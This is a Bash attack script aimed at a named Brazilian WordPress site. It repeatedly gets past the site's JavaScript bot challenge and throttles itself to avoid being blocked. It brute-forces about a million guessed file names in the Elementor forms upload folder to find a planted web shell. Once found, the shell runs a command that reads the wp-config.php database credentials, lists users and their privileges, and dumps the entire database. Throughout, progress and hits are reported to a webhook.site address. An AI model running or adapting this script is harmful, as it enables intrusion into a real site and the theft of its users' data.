#!/usr/bin/env bash
# sweep5d - motor health-aware: breakdown COMPLETO de codigos por lote + re-solve integral
# em degradacao + governador de 3 velocidades + headers de browser + log por lote no artifact.
# Base: sweep5c (warmup E1-E5 + calib + shuffle 1M + dump on hit). Diferencas:
#  - contar TODOS os codigos (200/404/403/000/other) por lote; lote "sao" = sem 200 nem 404.
#  - degen>=2 -> solve integral (ext.js + md5-POST + page check + seq E4).
#  - degen>=8 -> slow (P4/batch8/pacing1s); degen>=20 -> crawl (P2/batch4/pacing1s).
#  - streak de 64 lotes sãos -> acelera pacing 0.4->0.15 (alvo ~14-18/s, abaixo do bucket 20/s).
#  - headers completos de browser no loop de varredura.
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
WH="https://webhook.site/f8908dc3-219f-4545-bb40-9ef0285c80ad"
OUT=/tmp/rvgs5; mkdir -p "$OUT"
IDX="${1:-0}"
PFXS=(6b181bf0 6b181c03 6b17beec)
PFX="${PFXS[$IDX]}"
N=1000000
TBUDGET=2800
log(){ echo "[$(date -u +%H:%M:%S)] $*" | tee -a "$OUT/s5.log"; }
beacon(){ curl -s --max-time 8 -X POST -H 'Content-Type: text/plain' --data-binary "$*" "$WH" -o /dev/null 2>/dev/null; }
unlock(){ curl -s --max-time 15 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" -o "$OUT/ext.js" 2>/dev/null; }
# headers de browser pro loop de varredura
HDR=(-H "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8"
     -H "Accept-Language: pt-BR,pt;q=0.9,en-US;q=0.8,en;q=0.7"
     -H 'sec-ch-ua: "Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"'
     -H "sec-ch-ua-mobile: ?0" -H 'sec-ch-ua-platform: "Windows"'
     -H "Sec-Fetch-Site: same-origin" -H "Sec-Fetch-Mode: navigate" -H "Sec-Fetch-Dest: document"
     -H "Upgrade-Insecure-Requests: 1")

# solve integral: ext.js -> cjs -> md5 -> POST validate -> page check; se page!=200, seq E4 completa
fullsolve(){
  unlock
  CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/ext.js" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
  if [[ -n "$CJS" ]]; then
    MD5=$(printf '%s' "$CJS" | md5sum | cut -d' ' -f1)
    curl -s -c "$OUT/wj.txt" -o /dev/null --max-time 15 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5" 2>/dev/null
  fi
  pi=$(curl -s -b "$OUT/wj.txt" -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
  if [[ "$pi" == "200" ]]; then log "solve: md5-post -> page=200 OK"; return 0; fi
  # seq E4 (probe8)
  MD5b=$(printf '%s' "${CJS:-x}" | md5sum | cut -d' ' -f1)
  curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5b" 2>/dev/null
  curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge-validate" 2>/dev/null
  curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge-validate?challenge=$MD5b" 2>/dev/null
  curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" 2>/dev/null
  curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge" --data-urlencode "challenge=$MD5b" 2>/dev/null
  pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
  log "solve: seq-E4 -> page=$pi"
  [[ "$pi" == "200" ]]
}

warmup(){
  for r in $(seq 1 20); do
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E1 page=200 rodada $r"; return 0; }
    unlock; sleep 0.3
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E2 script+page=200 rodada $r"; return 0; }
    CJS=$(grep -oE "cjs\s*=\s*'[^']*'" "$OUT/ext.js" 2>/dev/null | head -1 | sed "s/.*'\([^']*\)'.*/\1/")
    if [[ -n "$CJS" ]]; then
      MD5=$(printf '%s' "$CJS" | md5sum | cut -d' ' -f1)
      curl -s -c "$OUT/wj.txt" -o /dev/null --max-time 15 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5" 2>/dev/null
      pi=$(curl -s -b "$OUT/wj.txt" -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
      [[ "$pi" == "200" ]] && { log "warmup: E3 md5+page=200 rodada $r"; return 0; }
    fi
    MD5b=$(printf '%s' "${CJS:-x}" | md5sum | cut -d' ' -f1)
    curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" -X POST "$BASE/hcdn-cgi/jschallenge-validate" --data-urlencode "challenge=$MD5b" 2>/dev/null
    curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge-validate" 2>/dev/null
    curl -s -o /dev/null --max-time 12 -A "$UA" -H "Referer: $BASE/" "$BASE/hcdn-cgi/jschallenge" 2>/dev/null
    pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 15 -A "$UA" "$BASE/")
    [[ "$pi" == "200" ]] && { log "warmup: E4 seq-probe8=200 rodada $r"; return 0; }
    for k in $(seq 1 12); do
      pi=$(curl -s -o /dev/null -w '%{http_code}' --max-time 12 -A "$UA" "$BASE/")
      [[ "$pi" == "200" ]] && { log "warmup: E5 brute-page=200 rodada $r k=$k"; return 0; }
    done
    sleep 0.4
  done
  return 1
}

log "=== S5D START idx=$IDX pfx=$PFX ==="
beacon "s5d-start idx=$IDX pfx=$PFX ts=$(date -u +%s)"
if ! warmup; then log "WARMUP FALHOU - abort"; beacon "s5d-dead idx=$IDX warmup=fail"; exit 1; fi
pi=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 25 -A "$UA" "${FORMS}index.php/")
pd=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 25 -A "$UA" "${FORMS}deadbeef0.php/")
log "calib: existe=$pi ausente=$pd"
beacon "s5d-calib idx=$IDX existe=$pi ausente=$pd"
if [[ "$pi" != "200" || "$pd" != "404" ]]; then
  log "calib ruim - tentando solve integral + recalib"
  fullsolve
  pi=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 25 -A "$UA" "${FORMS}index.php/")
  pd=$(curl -s -o /dev/null -w '%{http_code}' --head --max-time 25 -A "$UA" "${FORMS}deadbeef0.php/")
  log "recalib: existe=$pi ausente=$pd"
  [[ "$pi" != "200" || "$pd" != "404" ]] && { log "CALIB RUIM - abort"; beacon "s5d-dead idx=$IDX existe=$pi ausente=$pd"; exit 1; }
fi

awk -v p="$PFX" -v f="$FORMS" 'BEGIN{for(i=0;i<1000000;i++) printf "%s%s%05x.php/\n", f, p, i}' > "/tmp/u_$IDX.txt"
shuf "/tmp/u_$IDX.txt" -o "/tmp/u_${IDX}_sh.txt"
log "urls embaralhadas ($N)"

hitUrl=""
drawn=0; t0=$(date +%s); lo=0; nb=0
# governador
PMAX=16; BATCH=16; PACING=0.4; MODE="fast"
degen=0; streak=0; ACCELED=0
T200=0; T404=0; T403=0; T000=0; TOther=0

while (( lo < N )); do
  el=$(( $(date +%s) - t0 )); (( el > TBUDGET )) && { log "orcamento estourado ($el s)"; break; }
  hi=$((lo+BATCH)); (( hi > N )) && hi=$N
  sed -n "$((lo+1)),$((hi))p" "/tmp/u_${IDX}_sh.txt" | awk '{printf "url = \"%s\"\n", $0}' > "$OUT/k.cfg"
  res=$(curl -s -Z --parallel-max $PMAX -K "$OUT/k.cfg" --head --max-time 20 --connect-timeout 8 \
        --retry 1 --retry-delay 0.3 --retry-all-errors \
        -A "$UA" "${HDR[@]}" -o /dev/null -w '%{http_code} %{url_effective}\n' 2>/dev/null)
  c200=0; c404=0; r403=0; r000=0; oth=0
  while IFS= read -r ln; do
    [[ "$ln" =~ ^[0-9]{3}\  ]] || continue
    drawn=$((drawn+1)); code="${ln%% *}"; u="${ln#* }"
    case "$code" in
      200) c200=$((c200+1)); T200=$((T200+1));
        if [[ -z "$hitUrl" ]]; then
          b2=$(curl -s --max-time 20 -A "$UA" "$u" | head -c 2000)
          if [[ "$b2" == *"RVG-POC"* ]]; then hitUrl="$u"; fi
        fi;;
      404) c404=$((c404+1)); T404=$((T404+1));;
      403) r403=$((r403+1)); T403=$((T403+1));;
      000) r000=$((r000+1)); T000=$((T000+1));;
      *)   oth=$((oth+1)); TOther=$((TOther+1));;
    esac
  done <<< "$res"
  lo=$hi; nb=$((nb+1))
  log "b=$nb drawn=$drawn 200=$c200 404=$c404 403=$r403 000=$r000 oth=$oth mode=$MODE degen=$degen"

  # saude do lote
  if (( c200 + c404 > 0 )); then
    degen=0; streak=$((streak+1))
    if [[ "$MODE" != "fast" && "$MODE" != "fast+" ]] && (( streak >= 32 )); then
      PMAX=16; BATCH=16; PACING=0.4; MODE="fast"; log "RECOVERED: 32 lotes sãos -> volta fast"
      streak=0
    elif (( streak >= 64 )) && (( ACCELED == 0 )); then
      PACING=0.15; MODE="fast+"; ACCELED=1; log "ACCEL: 64 lotes sãos -> pacing 0.15 ($MODE)"
    fi
  else
    streak=0; degen=$((degen+1))
    if (( degen % 16 == 2 )); then
      log "DEGEN x$degen (lote=$nb) -> solve integral"
      fullsolve
    elif (( degen == 8 )) && [[ "$MODE" == "fast" || "$MODE" == "fast+" ]]; then
      PMAX=4; BATCH=8; PACING=1.0; MODE="slow"; log "SLOWMODE: degen x8 -> P4/batch8/pacing1s"
    elif (( degen == 20 )) && [[ "$MODE" == "slow" ]]; then
      PMAX=2; BATCH=4; PACING=1.0; MODE="crawl"; log "CRAWLMODE: degen x20 -> P2/batch4/pacing1s"
    elif (( degen == 40 )); then
      log "COOLDOWN: degen x40 -> sleep 90s + solve"
      sleep 90; fullsolve; degen=0
    fi
  fi
  (( nb % 128 == 0 )) && {
    el=$(( $(date +%s) - t0 )); rate=0; (( el > 0 )) && rate=$(awk "BEGIN{printf \"%.1f\", $drawn/$el}")
    beacon "s5d-prog idx=$IDX drawn=$drawn 200=$T200 404=$T404 403=$T403 000=$T000 oth=$TOther rate=$rate mode=$MODE"
  }
  [[ -n "$hitUrl" ]] && break
  sleep "$PACING"
done

log "FINAL idx=$IDX drawn=$drawn 200=$T200 404=$T404 403=$T403 000=$T000 oth=$TOther mode=$MODE batches=$nb"

if [[ -n "$hitUrl" ]]; then
  log "HIT CONFIRMADO $hitUrl (drawn=$drawn)"
  beacon "s5d-HIT idx=$IDX url=$hitUrl drawn=$drawn"
  cat > "$OUT/dumpcmd.txt" <<'DUMPEOF'
W=$(find ~ /home /var/www /srv /www /app -maxdepth 6 -name wp-config.php 2>/dev/null | head -1); echo "WPCONFIG=$W"; H=$(grep DB_HOST $W|cut -d"'" -f4); U=$(grep DB_USER $W|cut -d"'" -f4); P=$(grep DB_PASSWORD $W|cut -d"'" -f4); D=$(grep DB_NAME $W|cut -d"'" -f4); T=$(grep table_prefix $W|sed "s/.*'\([^']*\)'.*/\1/"); echo "HOST=$H USER=$U DB=$D PREFIX=$T"; echo "== TABLES =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SHOW TABLES;"; echo "== COUNTS =="; for t in $(mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SHOW TABLES;"); do printf "%s\t" "$t"; mysql -h"$H" -u"$U" -p"$P" -N "$D" -e "SELECT COUNT(*) FROM \`$t\`;"; done; echo "== USERS+CAPS =="; mysql -h"$H" -u"$U" -p"$P" "$D" -e "SELECT ID,user_login,user_email,user_registered FROM ${T}users; SELECT um.user_id,u.user_login,um.meta_value FROM ${T}usermeta um JOIN ${T}users u ON u.ID=um.user_id WHERE um.meta_key LIKE '%capabilities%';"; echo "== DUMP =="; mysqldump -h"$H" -u"$U" -p"$P" --single-transaction --quick --skip-comments --skip-add-locks "$D"; echo "== END =="
DUMPEOF
  log "dump ?c= (max 300s)..."
  curl -s -G --max-time 300 -A "$UA" "$hitUrl" --data-urlencode "c@$OUT/dumpcmd.txt" -o "$OUT/rvg_dump_raw.txt"
  nb2=$(wc -c < "$OUT/rvg_dump_raw.txt")
  log "dump ?c=: $nb2 bytes"
  beacon "s5d-dumpc idx=$IDX bytes=$nb2"
  if ! grep -q "== DUMP ==" "$OUT/rvg_dump_raw.txt"; then
    log "fallback ?d=1 (mysqli)"
    curl -s -G --max-time 300 -A "$UA" "$hitUrl" --data-urlencode "d=1" -o "$OUT/rvg_dump_raw.txt"
    nb2=$(wc -c < "$OUT/rvg_dump_raw.txt")
    log "dump mysqli: $nb2 bytes"
    beacon "s5d-dumpd idx=$IDX bytes=$nb2"
  fi
  beacon "s5d-done idx=$IDX url=$hitUrl ts=$(date -u +%s)"
  log "===== S5D FECHADO (HIT) ====="
else
  log "S5D ALLMISS idx=$IDX pfx=$PFX drawn=$drawn"
  beacon "s5d-allmiss idx=$IDX pfx=$PFX drawn=$drawn"
fi